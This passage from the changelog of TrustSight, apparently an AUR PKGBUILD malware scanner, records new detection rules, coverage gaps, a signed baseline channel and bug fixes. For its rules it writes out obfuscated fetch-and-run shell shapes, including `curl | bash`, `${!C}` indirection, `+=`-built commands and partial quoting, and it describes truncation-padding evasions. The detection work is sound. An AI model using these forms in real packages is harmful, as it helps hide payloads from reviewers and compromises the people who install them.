- **A signed-commit policy, enforced on critical paths.** Changes to the
  tokenizer, scoring, config, database, security gates, CI workflows,
  packaging, and baseline keys must be GPG-signed: `.github/CODEOWNERS`
  assigns those paths to the maintainer, the `verify-commit-sigs` workflow
  checks every critical-path commit in a pull request to `master`, and
  `CONTRIBUTING.md` documents key setup and the list of critical paths.

### Fixed

- **The release archive failed its own `check()` step.** Six tests in
  `tests/test_pkgbuild.py` read `packaging/aur/PKGBUILD`, which GitHub source
  archives exclude by `.gitattributes` `export-ignore` (a tarball cannot
  contain the PKGBUILD for its own checksum). `makepkg -si` from the v0.12.0
  archive aborted with six failures. The PKGBUILD-hygiene tests now skip when
  `packaging/` is absent, and still run in the repository checkout where the
  PKGBUILD lives.

### Stats

- 11 commits since v0.12.0
- 198 files changed, +2370 / -425
- 1536 tests, all passing
- Package version 0.12.1

## [0.12.0] - 2026-08-10

### Added

- **A release channel for every baseline.** All baselines the tool consumes
  now ship as signed GitHub release assets with the `baseline-` prefix:
  `baseline-seed.tar.gz` (the hashed novelty seed),
  `baseline-ioc-<source>-<incident>-manifest.json` / `-iocs.jsonl` (per-curator
  IOC baselines), `baseline-corpus.tar.zst` (the corpus baseline) and
  `baseline-manifest.json` (per-asset SHA-256, size and signature). Every
  asset carries a detached Ed25519 `.sig` under the pinned distribution key,
  verified before any payload is read; a download that does not verify is
  refused, never imported. New in the tool: `trustsight seed fetch` (download,
  verify, import), release-channel `ioc update` (per-curator verification
  preserved on top of the distribution signature), first-run auto-import of a
  missing seed from the channel, and `scripts/build_release_baselines.py`
  (build, sign, self-verify, manifest). The
  [`.github/workflows/baselines.yml`](https://github.com/emiliano-go/trustsight/blob/master/.github/workflows/baselines.yml)
  workflow builds and uploads the seed, IOC and manifest assets on every
  published release, signing with the `BASELINE_SIGNING_KEY` Actions secret;
  the corpus baseline is exported by the maintainer and uploaded per the
  publishing guide.
- **A security model, stated and enforced.** [`docs/security.md`](security-design/security-model.md)
  is now the canonical page: TrustSight as a program consuming hostile input
  (Part A), what a verdict claims and does not claim (Part B), an enforcement
  map (Part C), and a vulnerability disclosure policy written for a static
  analyser, with supported versions, severity timelines, and an explicit list
  of what is not a vulnerability (Part D).
- **`scripts/security_gates.py` and a CI job.** Forty-five gates, one per
  invariant: no interpreter or shell execution, version arguments
  shape-checked, network confined to the four fetch modules, one declared host,
  every request timed out, bounded rule matching, bounded and never-indirect
  expansion, data-driven rendering, no archive extraction, parameterised SQL,
  inert terminal output, coverage failing closed, a gap always shown with the
  band, FATAL integrity, seed and baseline containment, reserved names refused
  by every writer. The v0.12.0 additions guard the two new subsystems: an IOC
  match always carries its source (A13b), never contributes to the score (B1),
  is reported when expired rather than silently dropped, and never appears in
  the rule config layer; the novelty seed stores no plaintext identity (P1) and
  hashes deterministically. Three gates guard the
  documentation rather than the code: the maturity numbers in B3 must be derived
  from `scoring._MATURITY_THRESHOLD` rather than copied beside it; every link
  between pages under `docs/` must resolve to a file and an anchor that exist;
  and the doc and the gate list must still describe the same set, so a guarantee
  cannot be added to one without the other.
- **Coverage accounting (`src/trustsight/coverage.py`).** Four gaps are now
  first-class on `PackageFact` and in the JSON: `diff_truncated`,
  `line_truncated`, `tree_not_analyzed`, `unresolved_source`. A gap never adds
  points, but it constrains presentation two ways: it forbids an UNFLAGGED
  verdict (the run reports `Inconclusive` unless a HIGH or worse finding already
  stands), **and** it travels with the band wherever a person sees one, so an
  incomplete run renders as `High (incomplete analysis)` rather than `High`.
  That second half closes the decoy seam: pad past the cap, put the payload
  after the cut, and include one cheap deliberate HIGH in the visible prefix.
  Reported as a weight-0 `COVERAGE` entry in the breakdown and quoted in
  `unresolved_sources`. Machine output keeps `risk` bare with `coverage_gaps`
  beside it, plus `risk_label` for consumers that display a band.
- **`src/trustsight/safe_text.py`.** `clean()` and `safe_markup()` strip ANSI
  and OSC sequences, C0/C1 control bytes and DEL, and neutralise Rich markup,
  applied at every render boundary in `cli/`. Stored evidence and JSON output
  stay byte-exact.
- **`PackageFact.risk`.** The verdict band is now carried on the fact and read
  through `scoring.verdict_level()` (bare band, for machines) or
  `scoring.verdict_label()` (qualified, for people).
- **IOC Federation baseline system (v0.12.0, `src/trustsight/ioc_baseline.py`).**
  A signed, multi-curator, time-bounded inventory of known-bad artifacts
  (domains, file hashes, package names) that sits outside the heuristic score.
  Baselines are Ed25519-signed directories (`manifest.json` + `iocs.jsonl`),
  imported per source and replaced idempotently; each match names the curator
  that flagged it (attribution, not aggregation), carries its incident and
  evidence URL, and reports expiry rather than silently lapsing. A new
  `IOC Match` stage runs after rule matching and attaches
  `PackageFact.ioc_matches`; matches never enter `score_breakdown` and never
  move the number. New `[baselines.ioc]` config section, `ioc_entries` table,
  and `trustsight ioc {sources,import,update,list,export}` commands. See
  [the IOC reference](reference/ioc.md).
- **User-data hashing for the novelty seed (v0.12.0).** The bundled seed's
  ~36k maintainer names and emails are stored as salted SHA-256 hashes, not
  plaintext: the novelty and maturity signals need only "have we seen this
  identity before", never the literal string. A per-seed 32-byte salt defeats
  precomputed tables; the salt travels in `seed_meta`. Names and emails are
  normalised (`strip().lower()`) at one hashing chokepoint so the seed build,
  the plaintext-to-hashed migration, and every runtime lookup agree. An old
  plaintext seed is migrated on first run and the original table renamed to
  `maintainers_deprecated_backup`. New `maintainers_hashed` /
  `package_maintainers_hashed` tables and `trustsight seed {info,stats,migrate}`
  commands. Documented in [seed provenance](explanation/threat-intelligence.md).
- **Committed-file scanning (`differ.companion_source_hunks`).** A payload that
  ships as a file inside the AUR repo (declared in `source=()` or merely named
  by the recipe, e.g. `bash "${startdir}/helper.sh"`) is now read with the same
  rules as the PKGBUILD. The differ used to feed only `PKGBUILD`, `.SRCINFO`
  and `*.install` to the scanner, so a `curl | bash` moved one file over
  reached no rule; the whole current content of every companion the recipe
  names is scanned, so a payload committed earlier and referenced later is
  still seen. Unreferenced committed files are left alone.
- **Two coverage gaps.** `unresolved_source` now tracks a multi-line
  `source=()` array whose `$(...)` rides a continuation line, not only the
  opener; and `unresolved_parse_time` records a top-level command substitution
  that runs while makepkg *sources* the PKGBUILD for metadata, before any rule
  reads it. Both fail closed to `Inconclusive`.
- **R137 (Fetch Then Execute, CRITICAL).** The split download-then-run form a
  reviewer would read as two innocuous lines: a downloader writes a file and
  the same function later executes it. R001/R002 own the single-line pipe;
  R137 owns the split.

### Changed

- **The release channel is its own release kind.** Baseline assets
  (`baseline-*`) ship on `baseline-<date>` channel releases, published after
  the software release they serve so the tool's default `latest` channel
  resolves to them; software releases (`vX.Y.Z`) never carry baseline assets.
  The release baseline workflow only runs for `baseline-*` tags and manual
  dispatch.
- **The novelty seed no longer ships inside the package.** The 20 MB
  `src/trustsight/data/seed.db.gz` is gone from the repo, wheel and package;
  the seed is distributed as the signed `baseline-seed.tar.gz` release asset
  (v2 hashed format). First-run auto-import keeps working by fetching and
  verifying the channel asset (silently skipping on failure or offline), and
  `seed fetch` imports it on demand. The security model's network doctrine
  now names **two declared hosts**: `aur.archlinux.org` everywhere, and
  `github.com` confined to the new fetch module `release.py` (seed fetch,
  `ioc update`, first-run import), with the `network confined to the fetch
  modules` and `one network host, declared` gates updated to match.
- **`trustsight full-aur` is safe by default: no accidental whole-AUR scrape.**
  A missing snapshot used to silently trigger a from-scratch bootstrap that
  fetched every PKGBUILD in the AUR (~120k). That now **refuses** unless
  `--bootstrap` is passed. Every cycle, delta or bootstrap, is capped at
  `[limits] corpus_max_per_cycle` (default 2000) and resumes automatically, so
  a large amount of work advances in bounded, resumable chunks instead of one
  avalanche; a capped cycle does not advance the snapshot, run the corpus
  sweep, or export a half-built corpus until the transition completes.
  `--resume` is now implied (cycles resume on their own) and kept only for
  compatibility. The intended cadence is incremental: run `full-aur`
  periodically so each cycle fetches only the changed packages.
- **`trustsight full-aur` is faster, rate-limited, and shows progress.** The
  corpus build fetched one PKGBUILD per package serially, with feedback only
  every 1000 packages. PKGBUILDs are now fetched a window ahead, several at a
  time (`[limits] corpus_fetch_workers`, default 5); analysis stays serial and
  in package order so novelty still reads earlier packages' observations. The
  fetcher is a good citizen to the AUR's cgit (which rate-limits per IP and
  runs anti-scraping): a global aggregate rate cap (~5 requests/second) bounds
  the request rate regardless of worker count, and requests retry with
  exponential backoff on `429`, `5xx` and connection resets, honouring a
  `Retry-After` header. On an
  interactive terminal the analysis loop renders a live progress bar on stderr
  (current package, `M/N`, elapsed, ETA), and falls back to periodic log lines
  when there is no TTY or under `--json`. Benign per-package snapshot fallbacks
  (a VCS or `-bin` package with no tarball) dropped from a warning per package
  to debug, and a genuinely unfetchable PKGBUILD is counted and reported once.
  A latent `TypeError` on the reserved-name path (`_logger()` called without
  its argument) is fixed.
- **The tokenizer normalises partial quoting.** `c"u"rl` and `ba"sh"` are
  reconstructed to `curl` and `bash` before rules match, the non-empty twin of
  the empty-quote rule, so intra-word quoting no longer hides a literal from
  the resolved-line rules. A standalone quoted argument (a message, a URL, a
  `depends` entry with structure) keeps its quotes, so tokenisation for the
  other rules does not shift.
- **Maintainer identities hash through one chokepoint.** `db._hash_maintainer_value`
  delegates to `seed_build._hash_value`, and both normalise `strip().lower()`,
  so a maintainer whose name or email differs only in case or whitespace is one
  identity rather than a fresh novelty signal every time. The two formulas used
  to be copied in two modules; identical then, they could drift, and a drift
  would silently miss every lookup.

- **Declared verification is no longer credited (B10).** Checksums,
  `validpgpkeys`, GPG signature sources, source pinning and trusted-forge
  hosting were worth up to 25 points of discount. They are now weight-0
  findings in a new `P` namespace (`P001`-`P003`, `P005`-`P007`), reported in
  their own group under the line "TrustSight does not verify these claims. It
  reports that the recipe makes them." `[verification_evidence]` and
  `[pinning_weights]` are removed from the shipped config, so a local
  `config.toml` cannot reintroduce a credit, and `trusted_forge` is 0.

  These are **declared-practice findings**, not benign rules: they do not
  establish that anything is benign, only that the recipe declares a practice.
  Everything TrustSight sees is attacker-declared and TrustSight never fetches,
  so a signal an attacker can assert for free must not be able to lower a score.

  **Measured consequence.** Benign p95 moved 35 to 45 against the 3,246-diff
  corpus, and benign diffs above the 20-point threshold moved 8.9% to 16.3%.
  Separation still holds (benign p95 45 < malicious p5 60) with the margin
  narrowing from 25 to 15. The `control-bin-package-declared-source` fixture
  moved 20 to 35: it remains a control for the delivery rules and is no longer
  one for the threshold. Twenty is left as the published threshold because
  moving it is a calibration decision with its own evidence.

- **`docs/security.md` no longer claims 20 is the benign 95th percentile.** It
  was, before B10; it now sits at the 83.7th. The page states the measured
  distribution instead, and the gate fails if the stale claim returns.

- **Every page describing the subtractive model rewritten**: the scoring
  formula and tier map in `rules.md`, the Tier D tables in `evidence-tiers.md`,
  the "Why verification subtracts" section in `scoring-philosophy.md`, the
  worked examples and breakdown legend in `reading-a-report.md`, plus
  `configuration.md`, `explanation/index.md`, `corpus-and-priors.md`,
  `cold-start-and-maturity.md`, `auditing-before-update.md`,
  `configuring-rules-and-weights.md` and `index.md`. The calibration figures in
  `reading-a-report.md` were re-derived rather than adjusted: zero-rate 74.9% to
  69.1%, benign p95 30 to 45, test count 1,365 to 1,377.
- **Generators are record-preserving.** `gen_malicious_fixtures.py` no longer
  deletes diffs it does not own, `gen_injection_fixtures.py` merges with the
  existing record instead of overwriting it, and
  `gen_historical_holdout_fixtures.py` keeps curated entries verbatim.
  Regenerating any generator on a clean tree is now a no-op by construction.
- **R012 `user:` role marker relabelled as a negative control.** The engine
  deliberately excludes `user:` role markers (a question addressed to a model
  carries no instruction); the generator previously emitted
  `R012-v5.diff` as a positive, which failed the malicious-recall gate. It is
  now a documented negative (`must_not_fire: [R012, R013]`, `max_score: 0`).
- **`R029-known-dep-added` record dropped.** A vestigial placeholder
  (`must_fire: []`, `max_score: 0`, `known_packages` gate) with no rule
  implementation, no diff body, and no code path referencing it; keeping it
  would fabricate a fixture for a rule that does not exist.
- **Channel releases keep the canonical seed and prove their own plumbing.**
  The baselines workflow now checks the channel release for an existing
  `baseline-seed.tar.gz` before building: the canonical seed is
  maintainer-built from the full AUR mirror and uploaded, and CI rebuilds a
  lock-derived fallback only when it is missing (auditable but smaller, and
  never overwriting an uploaded seed). Every seed built by the published
  scripts now ships `trustsight-seed-v2/seed-provenance.json` (source mirror
  path and size, package, maintainer and observation counts, build timestamp
  and command line), written by `generate_seed.py --provenance-out` and
  copied into the archive by `build_hashed_seed.py --provenance`, so anyone
  can reproduce the seed and diff their record against the published one. A
  manual workflow run doubles as a pipeline test; see
   [publishing baselines](contributing/publishing-baselines.md#prepare-a-baseline-release).
- **Release tarballs no longer carry `packaging/`.** `export-ignore` keeps
  the PKGBUILD out of the GitHub source tarball, so the release artifact can
  no longer disagree with itself. The CI side of the checksum contract is
  v0.12.1: `release-pkgbuild.yml` computes the checksum from the served
  tarball, verifies it with `makepkg --verifysource`, and commits it to the
  default branch; `pkgbuild.yml` downloads the actual release tarball and
  fails the build on a checksum mismatch instead of building with
  `--skipchecksums`.
- **Machine-readable output stays machine-readable.** `review`, `inspect`,
  `history`, `list`, `corpus` and `ioc` in `--json` mode keep stdout a pure
  JSON document: warnings and progress events go to stderr, errors become a
  JSON error object with exit code 2, and `review --json` results carry an
  explicit `failed` flag, unconditional `suppressed_rules` and `ioc_matches`,
  and score fields only under `--score` and `--risk`. Negative `--limit`
  values and unknown `--type` values are rejected with a clean error instead
  of a traceback.
- **IOC and baseline handling hardened.** `ioc import` dedupes identical
  rows instead of crashing, keeps expired rows of a source across
  re-imports (`entries_skipped`), treats naive `expires_at` values as UTC,
  and reports malformed manifest versions or encodings as clean errors;
  `ioc update` honours `TRUSTSIGHT_OFFLINE`; `ioc export` refuses to
  overwrite an existing file; `ioc sources` drops the placeholder row. The
  seed and baseline import path rejects archive members that escape the
  extraction directory (absolute paths, `..` segments), `import-baseline`
  refuses a non-file path, and `db check` and `db backup` survive a corrupt
  database with readable errors and validate the backup output path.
- **`full-aur` refuses to do nothing silently.** An empty metadata fetch no
  longer clobbers the stored snapshot, fetch failures are wrapped in
  actionable errors, a missing `--sign` key is a hard error, invalid watch
  intervals are coerced to the floor, and a failed watch cycle is retried
  instead of killing the watcher. `config set` validates keys and value
  types and `config show` tolerates hand-edited non-integer weights;
  `override` tolerates null reasons and dedupes new entries; `forget
  --prune` refuses partial RPC replies and handles EOF on confirmation;
  discovery reports a friendly error when pacman is missing from PATH; the
  display layer escapes rich markup in untrusted messages.

### Added

- **B7, a change summary on every result.** `changes` on `PackageFact` and in
  the JSON, sibling to `findings` and `coverage_gaps`, so "nothing fired" cannot
  read as "nothing happened". Plain strings, no severity, never in
  `triggered_rules`; `.SRCINFO` and `.gitignore` suppressed as always-noisy.
- **B8, findings are checkable.** Content rules carry `file` and `line`; the 40
  rules that legitimately cannot (temporal, maintainer, corpus, longitudinal,
  dependency) declare an evidence class in `findings.NON_CONTENT_RULES` rather
  than omitting the field silently.
- **B9, no output grants permission to skip review.** A denylist over the
  rendering templates, which caught a live violation on its first run: the
  no-findings verdict ended "No risk signals fired." with no direction to
  review, and now reads "No published rule matched. Review the diff before
  building."
- **`scoring.FLAG_THRESHOLD`**, so the 20-point threshold is read rather than
  repeated.

### Fixed

- **Resolved rules lost their line numbers.** Fifteen shipped rules
  (`R001`, `R002`, `R003`, `R008`, `R012`, `R039`-`R045`, `R055`-`R057`)
  match `match_target = "resolved"`, and `apply_rules` looked a finding's
  location up in `line_map` by the finding's position in the compacted
  resolved list - but `line_map` is keyed by raw diff-line index, and the
  resolved list omits assignment lines, so the positions did not line up.
  Every resolved rule fired with no `file`/`line` (or, on a position
  collision, the wrong one). The tokenizer now records the raw diff-line
  index of each resolved string (`tokenize_and_resolve_indexed`), and
  `apply_rules` maps through it; `full_aur` gained the `line_map` it never
  passed. The B8 gate, which caught this in CI, now runs under
  `shipped_config()` so a local `rules.toml` that overrides a rule's
  `match_target` can never mask it again.

- **Three render bugs found by looking at the output, not by a gate.** The
  Score row printed the previous row's caption as the risk band (a `for label,
  value in rows` loop shadowed it); the tool's own `[cyan]` markup printed
  literally in the Rules Triggered rows, because it was passed to
  `Text.assemble`, which does not parse markup; and the declared-practice group
  left a ragged empty column for findings with no line number.

### Added (security model corrections)

- **B1 restated: determinism is algorithmic, not configurational.** "The same
  input always produces the same number" was false, and invited a Part D report
  under the nondeterminism clause: two operators with different `rules.toml` get
  different scores by design. Reports now carry a **`config_fingerprint`**, a
  digest over the effective ruleset, scoring weights, thresholds and active
  overrides, so the claim is checkable. Part D's clause now reads "the same
  input, under the same `config_fingerprint`, producing different numbers".
- **A14, the overarching resource guarantee.** A4 bounds what arrives, A5 what
  is matched, A6 what is expanded; together, no package-controlled input decides
  how much CPU, memory, network or disk this process uses. Every bound is a
  source constant rather than a function of the input, and every bound that
  drops content records a coverage gap, tying the guarantee to B2 so a bound can
  never be used as a quiet skip.
- **B9 inverted from denylist to structural requirement.** A denylist over
  phrasings is a treadmill. Every verdict now ends with a direction to review,
  and the primary gate asserts that the direction is **present** rather than
  that a phrasing is absent. Four of the five verdict paths were ending without
  one (first analysis, first analysis with versions, the FATAL path, and the
  signals path); FATAL now ends "Do not build this package. Inspect the diff and
  report it." The denylist is retained as a secondary check and is now scoped to
  **template text only**, via AST rather than a line regex, so a package named
  `safe-rs` or `clean-arch` cannot trip it. That is A7's separation applied to
  B9: templates are code-owned and checked, fields are package-owned and never
  checked.
- **A3: cloning executes nothing.** libgit2 runs no hooks on clone and
  TrustSight configures no `clean`, `smudge` or `fsmonitor` filter, the
  git-config paths where a fetch becomes an execution. Documented as a property
  of the library rather than a control this project adds.
- **A10: sanitisation is not transliteration.** A name built from
  homoglyphs renders as the characters it contains, because rewriting an
  identifier would misrepresent what is installed. Name-level confusability is a
  detection concern, not a rendering one.
- **Baseline import reports its delta** instead of warning on it: "N package(s)
  moved from no-history to warm". A threshold on "novelty dropped across many
  packages" would fire on the success case, since that is a baseline's entire
  function. A13's real defence is the bound on what a baseline may write.

### Fixed (audit pass)

- **`forget --prune` echoed database-stored package names raw.** The A10 gate
  exercised the review, inspect and corpus renders and not `forget`, `history`
  or `list`, so the one surface printing unsanitised names was outside it. Now
  cleaned, and the gate renders six surfaces instead of four.
- **`history` and `list` re-derived the band from the saved score**, so a run
  that `review` reported as `Inconclusive (incomplete analysis)` displayed a
  bare "Low" or "Medium" the next time it was listed, violating B2 on two
  surfaces. `scoring.stored_band()` now reads the band and gaps from the row's
  `fact_json`; rows written before that field existed fall back to the derived
  band and are reported as complete, which is the only honest thing to say
  about them. Band colour keys off the bare word via `display.band_colour()`.
- **The change summary never reported dependency changes.** Dead twice over:
  `fact.dependency_changes` was set by nothing, and `changes.summarise` read a
  `{op: names}` shape while `extract_dependency_changes` returns
  `{field: {added names}}`. Adding `depends=('qt6-svg')` now yields
  `depends: +qt6-svg`.
- **`DECLARED_DEFAULT` was defined and referenced nowhere**, so every declared
  practice rendered every time and B10's documented default-subset behaviour did
  not exist. Now applied: the surprising-by-absence set (`P002`, `P003`, `P005`)
  renders by default with "N more declared practice(s); --verbose to list them",
  and `P` findings no longer duplicate into the Rules Triggered block.
- **The calibration wording overclaimed.** `calibration_gates.py` re-computes
  benign p95 and malicious p5 on every push and nothing else, so the aggregate
  figures are a point-in-time measurement. `security.md` now says so, and
  `fire-rates.md` actually publishes the table it was said to publish.
- **The seed release path logs through a real logger.** `db.py` referenced a
  module `log` it never defined, masked until now by a broad exception
  handler, so failures while seeding from the release channel died without
  a reason; the module logger is defined and a test pins the failure path.
  `config.py`'s `\s` escape no longer triggers a SyntaxWarning, and
  `export.py` drops a dead assignment left over from the baseline export
  rework.

### Performance

- **Analysis is about 42% faster: 14.9 ms to 8.7 ms per diff**, and a full
  3246-diff corpus scan now completes in 31s. Detection is bit-identical: the
  calibration gates, the campaign fixtures and the whole suite were re-run after
  each change.
  - `tokenizer.resolve_added_lines` is memoised per thread. Twenty call sites in
    `analysis/` asked for the resolved form of the same diff and it was
    recomputed every time, about a third of the cost. Keyed on identity rather
    than equality, because hashing a multi-megabyte diff twenty times to avoid
    computing it twenty times is not a saving.
  - `rules._classify_enclosing_function` is memoised the same way, keyed on
    content because each of its fifteen callers holds its own copy.
  - `config.load_toml` gained `copy_result=False` for the six accessors whose
    callers treat the result as read-only. `load_rules` and `load_config` keep
    the deepcopy: `apply_rules` genuinely assigns to `rule["pattern"]`.
  - Both memos are thread-local. `review` analyses packages in a pool, and a
    shared cache would need its eviction sweep to be atomic with the insert; it
    is not, and a `KeyError` in a worker surfaces as "this package was NOT
    vetted". Five tests pin the properties that make the memos safe: no sharing
    between callers, no confusion between diffs, no leakage across threads, and
    no mutation of the shared config tables.

### Fixed

- **The truncation bypass.** Padding a diff past `max_diff_bytes` and appending
  the payload turned a High into a Low. `diff_truncated` was set, serialised,
  and consumed by nothing but a sentence prepended to the verdict. It is now a
  coverage gap, and `scan_diff` applies the same cap the git path always did.
- **`Inconclusive` was computed and then discarded.** Every CLI path re-derived
  the band with `risk_level(final_score)`, which cannot express it, so the
  downgrade never reached the output.
- **AUR-controlled text reached the terminal raw.** Package names, maintainer
  names, file paths and quoted evidence could clear the screen, forge a
  verdict, recolour a row, or abort the render of a whole review batch with an
  unbalanced Rich tag.
- **A seed could rewrite the database it was merged into.** `import_seed`
  copied `seed.metadata` wholesale with `INSERT OR REPLACE` and overwrote
  `maintainer_counts`. It is now limited to the two keys a seed owns, cannot
  raise a locally learned maintainer count (which would suppress R071/R090),
  and records the imported artifact's SHA-256 and origin.
- **A FATAL rule could be deleted from `rules.toml`.** `override.py` already
  refused to suppress a FATAL *finding*; deleting or downgrading the *rule* was
  unguarded. `config.enforce_fatal_rules()` now re-asserts the shipped FATAL
  set in memory at load, warns, and writes nothing back.
- **The AUR metadata fetch had no timeout and no response cap**, unlike every
  other fetch path. It is on the default `review` path, so it was the one that
  would hang.
- **Rule patterns ran on unbounded lines.** Input is clamped to 8 KiB per
  logical line before matching, which bounds every pattern at once. The clamp
  is itself a truncation seam, so a diff containing an over-length line now
  records the `line_truncated` coverage gap rather than skipping the tail
  silently.
- **`_MAX_EXPANSION_DEPTH` was declared and never applied.** Removed, along
  with a dead helper in `resolve_expansions`. A bound nothing enforces reads
  like a guarantee. The bounds that are real (passes, value length, line
  length, table size, and refusing `${!x}` and `${#x}`) are now stated as
  invariant A6.
- **Config lists became regex.** `hosts.toml` ports and TLDs are now escaped
  before being joined into the R047/R048 patterns.
- **`corpus pivot` read a snapshot from the working directory**, so the answer
  depended on where the command was run and a planted file could steer it. One
  location now, under the config directory.
- **Three more instances of one recurring failure**, now written up in
  [reviewing a security control](contributing/security-review.md): a control
  applied at one of several equivalent call sites, with the gate pointed at a
  covered one.
  - `terminal output is inert` exercised `review`'s renderer only.
    `_inspect_rich` interpolated a rule id raw and leaked escape sequences; the
    gate now renders through four paths and names them in its result, and
    `cli/corpus._render_pivot` was extracted from its command so it could be
    one of them.
  - Four of the five `PackageFact` producers set `coverage_gaps`. The
    first-analysis path declared `tree_analyzed=True` having read no tree at
    all and reported a bare "Low". The new `every result declares its coverage`
    gate walks the AST for every construction, so a sixth producer fails rather
    than shipping a false coverage claim.
  - `pacman -Sl <repo>` had no `--` separator, unlike the `pacman -Q` call
    beside it. The repo name is operator input rather than package input, so
    this is consistency rather than a hole, but the separator is free.
- **The line clamp only covered half the rule engine.** A5 claimed the 8 KiB
  per-line bound applied to every pattern "in a way that no per-pattern audit
  can". It applied to `apply_rules`, which runs the ~30 patterns in
  `rules.toml`, and not to the ~88 patterns emitted from `analysis/`, which
  match the diff text directly. Measured on one 5 MiB line: 0.17s through
  `apply_rules`, 15.06s through the code-emitted rules, an attacker-chosen
  multiplier on review time bounded only by `max_diff_bytes`. `rules.clamp_text`
  now clamps the text handed to the code rules at all three call sites,
  shortening lines without dropping them so line numbers stay aligned. Same
  input is now 0.54s end to end, with `line_truncated` still recorded. The gate
  was measuring `apply_rules` alone, which is why it reported the property as
  held; it now measures `scan_diff` end to end and asserts the gap is recorded,
  so bounding the work cannot silently bound the evidence.
- **The reserved-name guard covered one writer of three.** `upsert_package`
  refuses `__seed__` and any `__`-prefixed name; `save_package_profile` and
  `save_pkgbuild_snapshot` did not, and both are on the `import_baseline` path.
  AUR names may begin with an underscore, so `__seed__` is registrable. No leak
  into user-facing queries was reachable (those filter the sentinel), so this
  was a latent inconsistency rather than a demonstrated exploit. All three
  writers now refuse, `db.is_reserved_name` lets corpus callers skip instead of
  raising, and the baseline importer treats a rejected row like a nameless one:
  logged and skipped, never fatal to the import.
- **A heading rename could silently break every link to it.** Renaming a
  section leaves every sentence on the page true and quietly disconnects the
  claims that pointed at it, with nothing failing anywhere: the documentation
  form of skipping content without recording a coverage gap. It nearly happened
  when B2 was reworded. The `doc cross-references resolve` gate now walks every
  `docs/**` link, resolves the file and the anchor, and fails the build on a
  dangling one. Inline code and fenced blocks are excluded, since a rule
  pattern such as `(?<![^\x00-\x7F])[...]` contains `](...)` and is not a link.
- **Two `--help` tests asserted on styled bytes.** Rich renders an option's
  leading hyphen as its own span, so the literal `--repo` is not in the output
  even though the flag is there, and which spans Rich splits moves between
  versions. The assertions now strip styling with the project's own
  `safe_text.clean`, which makes them width- and version-independent and
  exercises the sanitiser at the same time.
- **`differ.map_diff_lines` corrupted filenames.** `lstrip("b/")` strips
  characters, not a prefix, so `+++ b/build.sh` reported findings against
  `uild.sh`.

### Changed

- **`docs/contributing/security-review.md`**, a new page: how to scope a gate so
  it covers the entry point an attacker reaches, the four times this project got
  it wrong, and a table of which gates enumerate the whole source and which
  sample a single path.
- **Punctuation normalised across the docs** to `: ; , () -`, with no em dashes,
  en dashes or spaced `--` anywhere. Pinned by `test_docs_use_standard_punctuation`,
  because it had drifted back three times.
- **`docs/security.md` reorganised around a thesis.** The page now opens with
  the position it is defending (TrustSight is the instrument panel, not the
  airworthiness certificate; a sensor that was never wired must not read the
  same as a sensor reporting zero) and the evidence taxonomy that follows from
  it, before the four parts that make it enforceable. The operative claim
  is that the tool must never move between taxonomy rows silently, which is
  what Part B's coverage rules and Part C's gates exist to prevent.
- **`--watch` is described in Part A.** A watch loop changes the volume of
  fetching, not its shape: per-request bounds still apply, plus an interval
  floor and an optional cycle count. The absence of any hook or notification
  command is now stated explicitly, along with the boundary such a hook would
  need if one is ever added, since it would receive attacker-influenced JSON.
- **`docs/security.md` states its assumptions.** The trust boundary is now
  explicit and complete: the Python runtime, the operating system, local
  filesystem permissions, the TLS trust store, CI, and the tool's dependencies
  (`rich`, `pygit2`, `typer`, `tldextract`, SQLite, `libc`) are all trusted
  rather than defended. If any of them is compromised, the page states, the
  model no longer applies. What was implicit is now the border.
- **Rendering has no model in it, and that is now a stated invariant.** Verdict
  text is a template keyed by rule id filled with named evidence fields;
  values are substituted, never re-expanded or evaluated, and no template comes
  from package-controlled text. The output path therefore has no network
  dependency, no nondeterminism, and no prompt-injection surface. R012 still
  detects injection aimed at whoever reads the diff.
- **Maturity numbers made exact across the docs.** `_MATURITY_THRESHOLD` is 50,
  so the Inconclusive gate at `maturity < 0.5` means fewer than 25 recorded
  analyses. Pages variously said "50 observations" or "approximately 25"; they
  now say both numbers and how they relate.
- **Documented claims corrected to match the code.** The `source_resolution`
  field named in four pages never existed; "no external API is involved" was
  false (four AUR endpoints, now stated precisely); the Inconclusive predicate
  was documented as stricter than it is; R122 is documented as having no call
  site rather than implying corpus-side coverage it does not have; the exit
  code table claimed a flag-driven exit that was never implemented, and
  `docs/guides/using-in-ci.md` gated on a JSON shape `review --json` does not
  emit.
- **The exit-code contract is now enforced, not just documented.** An
  operational failure exits 2 everywhere: `cli/main()` wraps the app so an
  uncaught failure exits 2 with a message on stderr, and the remaining
  operational `Exit(1)` sites (review discovery, inspect not-found, forget
  prune/abort, override add/remove, db check, lint-rules) now exit 2. Exit 1
  is no longer used by any command; a verdict still never changes the exit
  code.

### Added

- **R132: a command or shell named through `${!name}` indirection.**
  `C=curl; ${!C} url | bash` runs curl while the recipe carries no literal
  curl and no literal shell for R001/R002/R129/R121 to name, because the
  tokenizer refuses to evaluate indirection it cannot know statically.
  Flagging the indirection itself (CRITICAL, obfuscation, staged
  `anti_analysis`) closes that whole family; the benign `${!arr[@]}` and
  `${!prefix*}` key-and-name-listing forms are excluded by construction.
- **The evasion fixture corpus (`scripts/gen_evasion_fixtures.py`).** Recipe
  shapes that bypass the engine are written down *before* they are closed and
  kept as the record of what the engine can and cannot yet see. Six original
  evasions (indirect expansion, `+=`-accumulated commands and deps,
  heredoc-fed and heredoc-written recipes), of which five are now detected
  and relabelled into the recall corpus, plus three new open gaps filed for
  the rules that will close them: R133 (array-subscript routing), R134
  (nameref routing) and R135 (command-substitution spelling). Each fixture
  enforces its state in both directions: an open gap must fail its label,
  a relabelled fixture must pass it, so a patch that closes a gap turns
  `gate_known_gaps_unchanged` red instead of leaving a stale record.

### Changed

- **The source-bucket prior scores at its worst URL, not its sum.** Each
  added URL contributed its bucket modifier individually, so appending the
  same suspiciously hosted URL many times (the `discord_arch_electron`
  case: ~26 entries at +20 each) stacked into CRITICAL on the strength of a
  single weak fact. The prior is now the maximum modifier over all added
  URLs: one diff whose provenance is unknown, not thirty separate facts,
  which restores the calibration separation (benign p95 strictly below
  malicious p5). `homograph_attack` still dominates at +30, and trusted
  forges still contribute nothing.
- **The assignment resolver accumulates `+=`.** `_ASSIGNMENT_RE` now reads
  the operator: `=` is a fresh binding, `+=` appends to the current value
  (a fresh name starts empty, matching bash). A fetch command assembled
  across `C+=curl` / `C+=' https://…'` lines therefore resolves to a
  literal `curl https://… | bash` that R001 owns, instead of staying an
  opaque `$C` the literal-matching rules step over.
- **The synthetic fixtures now validate under the shipped config before
  writing.** `scripts/gen_malicious_fixtures.py` resolves labels against the
  same cold-DB, `shipped_config()` context `scan_malicious` runs in, so a
